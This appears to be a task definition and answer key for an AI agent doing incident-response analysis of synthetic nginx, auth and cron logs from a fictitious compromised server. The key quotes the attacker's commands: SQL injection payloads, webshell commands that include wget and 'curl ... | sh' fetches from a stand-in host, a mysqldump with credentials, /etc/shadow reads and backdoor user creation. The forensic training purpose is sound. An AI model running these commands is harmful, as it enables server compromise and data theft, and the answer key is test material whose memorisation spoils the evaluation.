# 06 - Web server compromise in ~95,000 log lines

What this shows: the agent loads three days of nginx, auth and cron logs (SQL with duckdb, or awk/grep), separates attackers from normal traffic, decodes webshell commands and builds a correlated timeline with IOCs.

## Upload
`files/webserver_logs.zip` (1.0 MB; access.log 66,633 lines, auth.log 21,774, cron.log 5,568, collection_note.txt). Fictitious host web01.corp.example, 16-18 Nov 2026, all times UTC.

## Prompt
These are logs from a web server we think was hacked. Find out how they got in, what they did, and when. Give me a timeline and IOCs.

Follow-up: Turn the IOCs into a short Sigma rule set and tell me what to check on the host itself.

## A good answer contains
Attacker IPs and roles
- 203.0.113.45: recon + SQL injection. gobuster/3.6 directory brute force 17 Nov 01:12:03-01:22:08 (2,519 requests, 2,498 of its 404s, top 404 source by far); then sqlmap/1.8.11 on `/search?q=` 02:06-02:18:18 (295 requests: `'`, `SLEEP(5)`, `UNION SELECT NULL...`, ending in `UNION SELECT ... FROM admin_users`, URL encoded). Later logs in over SSH with the backdoor account `support` (18 Nov 01:03:26) and runs `sudo cat /etc/shadow`, `sudo crontab -l`.
- 198.51.100.23: hands-on operator. Admin login `POST /admin/login.php` 302 at 02:49:02 (creds from the SQLi), `POST /admin/upload.php` at 02:58:14, webshell `/uploads/img_2911.php` first hit 03:01:05 (blends in with legit img_2905-2913.jpg uploads by 10.20.5.14). SSH pivot: `Accepted password for deploy from 198.51.100.23 port 51544` at 03:22:47 (deploy normally logs in with a key from 10.20.8.30).
- 192.0.2.150: SSH password brute force 16 Nov 21:40-17 Nov 00:52, 3,306 "Failed password" (2,809 invalid users + 497 root). Never succeeded, never tried `deploy`: noise / separate actor.
- Low-volume internet scanners 192.0.2.201 / .202 (18 requests each): background noise, not the incident.

Webshell commands (`?c=` base64, URL encoded), 17 Nov: 03:01:31 `id`; 03:02:10 `uname -a`; 03:02:58 `cat /etc/passwd`; 03:04:20 `ls -la /var/www/html`; 03:05:02 `cat /var/www/html/config.php`; 03:06:40 `wget -q http://dl.mirror-cdn.test/x/lin.sh -O /tmp/.x.sh`; 03:08:15 `mysqldump -u shopapp -pSh0pDemo2026 shopdb | gzip > /var/www/html/uploads/db_dump.sql.gz`; 03:10:44 `ls -la /var/www/html/uploads`; 03:14:02 `rm -f .../db_dump.sql.gz`.

Exfiltration: `GET /uploads/db_dump.sql.gz` 200, 48,213,577 bytes (~46 MB), 03:12:40 by 198.51.100.23 (largest response in the log).

Privilege + persistence (auth.log / cron.log), as deploy via sudo: 03:23:30 `sudo -l`; 03:24:12 `useradd -m -s /bin/bash support` (UID 1002); 03:24:40 `usermod -aG sudo support`; 03:25:03 `passwd support`; 03:27:12 `crontab /tmp/.c` -> `(root) REPLACE (root)`; from 03:28:01 root cron every minute `curl -s http://dl.mirror-cdn.test/k.sh | sh` (2,672 runs to 18 Nov 23:59:01).

IOCs: 203.0.113.45, 198.51.100.23, 192.0.2.150, dl.mirror-cdn.test (/x/lin.sh, /k.sh), /var/www/html/uploads/img_2911.php, /tmp/.x.sh, /tmp/.c, user `support`, DB creds of shopapp + deploy password to rotate.

## Example duckdb SQL
```sql
CREATE TABLE web AS SELECT r.ip, strptime(r.ts,'%d/%b/%Y:%H:%M:%S %z') ts, r.method, r.path,
  r.status::INT status, r.bytes::BIGINT bytes, r.ua
FROM (SELECT regexp_extract(line,
  '^(\S+) \S+ \S+ \[([^\]]+)\] "(\S+) (\S+) [^"]*" (\d+) (\d+) "[^"]*" "([^"]*)"',
  ['ip','ts','method','path','status','bytes','ua']) r
  FROM read_csv('access.log', columns={'line':'VARCHAR'}, delim='\t', quote='', escape='', header=false));
-- top 404 sources
SELECT ip, count(*) FILTER (status=404) n404, min(ts), max(ts), any_value(ua) FROM web GROUP BY ip ORDER BY n404 DESC LIMIT 5;
-- biggest downloads (exfil)
SELECT ts, ip, path, bytes FROM web ORDER BY bytes DESC LIMIT 5;
-- webshell calls
SELECT ts, ip, url_decode(path) FROM web WHERE path LIKE '/uploads/%.php%' ORDER BY ts;
```

## Tools it will likely use
duckdb or pandas, grep/awk/sort/uniq, python base64/urllib (or binary-refinery), unzip.

## Expected run time
1-3 minutes.

## How it was made / safety
- `src/gen_logs.py` (stdlib only, fixed seed, fixed zip timestamps) generates everything; `src/build.sh` runs it in `python:3.13-slim`.
- Only documentation IPs, RFC1918 internal hosts, .example/.test names, fake people (Alex Demo). Commands, URLs and the cron line exist only as text in logs; nothing executable is included.
- Validated with `src/validate.sh` (throwaway python:3.13-slim + duckdb): top 404 IPs and counts, gobuster/sqlmap time windows, exfil row and bytes, all 9 decoded commands, SSH brute force count, the deploy SSH success line, useradd/usermod/passwd/crontab sudo lines, cron REPLACE + first persistence line + 2,672 runs. All facts above came out of the file.
- Not checked: the run inside the real LibreChat sandbox.
